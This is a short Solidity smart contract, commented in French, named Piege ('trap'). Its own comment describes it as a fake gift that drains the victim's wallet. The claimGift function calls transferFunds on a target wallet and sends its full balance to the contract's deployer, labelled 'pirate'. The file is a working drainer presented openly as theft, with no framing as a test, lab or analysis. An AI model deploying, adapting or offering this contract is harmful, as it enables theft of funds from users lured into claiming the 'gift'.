// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IPortefeuille {
    function transferFunds(address payable destinataire, uint256 montant) external;
}

/// Faux cadeau qui vide le portefeuille de la victime.
contract Piege {
    address payable public pirate;

    constructor() {
        pirate = payable(msg.sender);
    }

    function claimGift(address portefeuille) external {
        IPortefeuille(portefeuille).transferFunds(pirate, portefeuille.balance);
    }
}
